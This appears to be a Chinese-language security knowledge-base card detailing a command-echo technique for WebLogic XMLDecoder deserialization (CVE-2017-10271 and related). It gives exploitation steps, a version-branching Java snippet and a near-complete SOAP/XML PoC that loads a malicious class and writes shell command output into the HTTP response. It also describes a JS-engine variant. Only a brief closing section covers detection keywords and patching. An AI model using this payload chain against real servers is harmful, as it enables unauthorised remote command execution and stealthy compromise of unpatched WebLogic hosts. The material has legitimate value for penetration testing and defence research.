---
id: web-java-component-weblogic-xmldecoder-universal-echo-servletresponse
title: WebLogic XMLDecoder 反序列化通用命令回显：当前线程 getCurrentWork 分流 10/12 版本取 ServletResponseImpl 写响应
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-xmldecoder-universal-command-echo
tags:
- weblogic
- xmldecoder
- deserialization
- echo
- command-execution
- cve-2017-10271
- cve-2019-2725
cve:
- CVE-2017-3506
- CVE-2017-10271
- CVE-2019-2725
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: WebLogic 10.3.6、12.1.3（原文测试版本；作者称两版本附近基本适用，12.2.1.4 之后不能用该方式构造，未实测）
verification:
  verified_by: verifier-V878
  verified_at: '2026-11-16T22:43:37+08:00'
  notes: 已对照原文与图01-59核对：WebLogic10 Thread.currentThread→getCurrentWork→getResponse→getServletOutputStream().writeStream+getWriter().write("") 回显XML与img25一致、Burp whoami回显 desktop-qjqvfpc\qing（img31/32）；WebLogic12 getCurrentWork 返回 ContainerSupportProviderImpl$WlsRequestExecutor，connectionHandler 字段由该内部类自身声明（img20）、反射取 HttpConnectionHandler#getServletResponse（img17）、10 ServletRequestImpl#getResponse（img28）、通用分流代码（img27）。已修正：原稿误把 connectionHandler 归为父类 ServerWorkAdapter 成员、把空 write 解释为触发缓冲刷新、JDK1.7 改为原文建议口径、12.2.1.4 表述加原文未实测口径。affected_versions 按原文测试版本10.3.6/12.1.3与适用边界设置。未验证点：未复跑回显；RMI/JNDI 变体为原文否定性结论已如实记录；另13张servlet章节远端图未下载，不影响本卡；按 worker brief 不写 sources。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-xmldecoder-universal-echo-servletresponse/
draft: false
kb_aliases:
- WebLogic XMLDecoder 回显
- getCurrentWork 回显
- ContainerSupportProviderImpl connectionHandler
- ServletResponseImpl writeStream
- wls-wsat 命令回显
- WebLogic 10 12 通用回显
---

## 一句话结论

WebLogic 10/12 的 XMLDecoder 反序列化（wls-wsat 等入口）在请求工作线程中执行，可以通过 `Thread.currentThread().getCurrentWork()` 拿到当前请求的 WorkAdapter：WebLogic 10 直接强转为 `ServletRequestImpl` 调 `getResponse()`；WebLogic 12 返回 `ContainerSupportProviderImpl$WlsRequestExecutor`，需反射其私有 `connectionHandler` 字段得到 `HttpConnectionHandler` 再调 `getServletResponse()`。两者最终都拿到 `ServletResponseImpl`，用 `getServletOutputStream().writeStream(进程输入流)` 加 `getWriter().write("")` 即可把命令输出写回 HTTP 响应，实现无文件、不出网场景下的命令回显。

## 原理

- **执行线程即请求线程**：经由 wls-wsat 的 XMLDecoder 反序列化在 WebLogic 工作线程（`weblogic.work.ExecuteThread`）中执行，而该线程的 `getCurrentWork()` 返回与当前 HTTP 请求绑定的 `WorkAdapter` 实例，因此可以从线程上下文反向拿到 request/response 对象。
- **WebLogic 12 的获取链**：`getCurrentWork()` 返回 `ContainerSupportProviderImpl$WlsRequestExecutor`（继承 `ServerWorkAdapter`、实现 `RequestExecutor` 的内部类），该内部类自身声明 `private final HttpConnectionHandler connectionHandler` 字段。该字段私有且无 getter，原文通过 `getDeclaredField("connectionHandler").setAccessible(true)` 反射取得 `HttpConnectionHandler`，再调用其 `getServletResponse()` 得到 `ServletResponseImpl`。
- **WebLogic 10 的获取链**：`getCurrentWork()` 的运行时类型直接是 `ServletRequestImpl`（继承 `ServerWorkAdapter`→`WorkAdapter`），`ServletRequestImpl` 提供 public 的 `getResponse()` 直接返回 `ServletResponseImpl`，因此可把 `WorkAdapter` 强转为 `ServletRequestImpl` 使用。
- **输出原语**：`weblogic.servlet.internal.ServletResponseImpl` 同时提供 `getServletOutputStream()`（返回 `ServletOutputStreamImpl`，其 `writeStream(InputStream)` 复制输入流到响应）与 `getWriter()`（PrintWriter）。执行命令后把 `Process.getInputStream()` 传给 `writeStream`，随后按原文写法再调用 `getWriter().write("")`，命令结果即出现在反序列化请求的 HTTP 响应里。
- **为什么需要版本分流**：10 与 12 的 `getCurrentWork()` 返回类不同，直接按固定类型强转会在另一版本抛异常；按类名是否包含 `ContainerSupportProviderImpl` 或是否 `instanceof ServletRequestImpl` 分流后，两版本可共用同一恶意类。
- 原文测试环境为 WebLogic 10.3.6 与 12.1.3；作者说明该构造对这两个大版本附近基本适用，12.2.1.4 之后不能再用该方式构造（作者未实测）。

## 触发条件

- 目标存在可触发 XMLDecoder 反序列化的入口（wls-wsat 的 CVE-2017-3506/10271、CVE-2019-2725 的 _async 等），攻击者能提交 XML 并由工作线程解析。
- 目标为 WebLogic 10.x / 12.1.x 一线（原文称 12.2.1.4 之后不能再用该方式构造，未实测）。
- 反序列化请求需保持连接以读取响应（HTTP 同步请求即可）。
- 不出网、不能写文件、负载均衡轮询导致 webshell 不可靠的场景最适合该回显方式。

## 利用步骤

1. 构造 XMLDecoder 恶意类：`say(String cmd)` 中按操作系统拼 `ProcessBuilder`（Linux `/bin/bash -c cmd`，Windows `cmd.exe /c cmd`），`redirectErrorStream(true)` 后 `start()`，返回 `Process` 或输入流。
2. 把恶意类编译为低版本字节码（原文建议用 JDK 1.7 编译，避免高版本 class 在低 JDK 上抛 Unsupported major.minor version），base64 或 hex 编码后嵌入 XML：`<void class="sun.misc.BASE64Decoder" method="decodeBuffer" id="byte_arr">` 或 `<void class="weblogic.utils.Hex" method="fromHexString" id="cls">`，再用 `org.mozilla.classfile.DefiningClassLoader#defineClass` 加载并 `newInstance` 调用 `say`，`id="proc"` 保存返回对象。
3. 拼接回显段：`Thread.currentThread()` → `getCurrentWork()` → 按版本分流取 `ServletResponseImpl` → `getServletOutputStream().writeStream(proc)` → `getWriter().write("")`。
4. 通过 wls-wsat 端点发送 SOAP POST（WorkContext 头内放上述 `<java>` XML），响应体即为命令输出；原文以 Burp 重放验证 whoami 回显。
5. 通用恶意类写法（10/12 分流）：
```java
ExecuteThread et = (ExecuteThread) Thread.currentThread();
WorkAdapter wa = et.getCurrentWork();
ServletResponseImpl resp;
if (wa.getClass().getName().contains("ContainerSupportProviderImpl")) {
    Field f = wa.getClass().getDeclaredField("connectionHandler");
    f.setAccessible(true);
    HttpConnectionHandler h = (HttpConnectionHandler) f.get(wa);
    resp = h.getServletResponse();
} else if (wa instanceof ServletRequestImpl) {
    resp = ((ServletRequestImpl) wa).getResponse();
}
Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
resp.getServletOutputStream().writeStream(p.getInputStream());
resp.getWriter().write("");
```
6. JS 引擎变体（更简单）：用 `javax.script.ScriptEngineManager` 的 `getEngineByName("js").eval(jsCode)` 执行 JavaScript，JS 中同样调用上述上下文获取与输出逻辑。

## PoC

XML 结构（WebLogic 10 版本的核心回显段，原文截图）：

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java>
        <void class="weblogic.utils.Hex" method="fromHexString" id="cls"><string>HEX_HOSTILE_CLASS</string></void>
        <void class="org.mozilla.classfile.DefiningClassLoader">
          <void method="defineClass">
            <string>com.example.XmlExp</string>
            <object idref="cls"/>
            <void method="newInstance">
              <void method="say" id="proc"><string>whoami</string></void>
            </void>
          </void>
        </void>
        <void class="java.lang.Thread" method="currentThread">
          <void method="getCurrentWork">
            <void method="getResponse">
              <void method="getServletOutputStream">
                <void method="writeStream"><object idref="proc"/></void>
                <void method="flush"/>
              </void>
              <void method="getWriter"><void method="write"><string></string></void></void>
            </void>
          </void>
        </void>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
```

WebLogic 12 需把 `getCurrentWork` 后的链路换成反射 `connectionHandler`→`HttpConnectionHandler#getServletResponse`；原文以编译好的通用恶意类替代 XML 内联分流。响应回显示例：`desktop-qjqvfpc\qing`。

## 变体与关联

- **JS 引擎回显（原文推荐，简单）**：`Class.forName("javax.script.ScriptEngineManager").newInstance().getEngineByName("js").eval(js)`，JS 内复用同一上下文获取逻辑。
- **不适用的回显思路（原文实测结论）**：URLClassLoader 抛异常回显——xmldecoder 场景异常不会随响应抛出；RMI 抛 `RemoteException` 回显——WebLogic 实现多抛 RemoteException 且不回显；RMI 绑定实例回显（weblogic_cmd 的 ClusterMasterRemote 套路）在 xmldecoder 打入时因 `proc.getInputStream()` 出现 StackOverflowError/未解问题，原文未打通。
- **JNDI 回显**：绑定 Reference 到 JNDI 树，需要能出网且会在控制台 JNDI 树暴露恶意类，原文认为必要性低。
- 入口漏洞细节见 `web-java-component-weblogic-workcontext-xmldecoder-cve-2017-10271`；同场景内存马见 `web-java-component-weblogic-filter-memshell-universal-cachedclasses-registerfilter`。

## 检测与防御

- 修复 WebLogic XMLDecoder 反序列化入口（wls-wsat/异步组件），限制 `/wls-wsat/*` 访问；打全对应 CPU 补丁。
- 监控 WorkContext 请求中的异常 XML（`java.beans.XMLDecoder`、`DefiningClassLoader`、`Class.forName`、`getCurrentWork`、`connectionHandler` 等特征）。
- WAF/流量设备对 wls-wsat 请求体做 XMLDecoder 关键字与 hex/base64 大块数据的检测；对同一来源高频 500/异常响应告警。
- 主机侧限制 WebLogic 进程命令执行（Java 安全管理器/容器逃逸检测），并对 `ProcessBuilder` 高频调用做 EDR 监控。
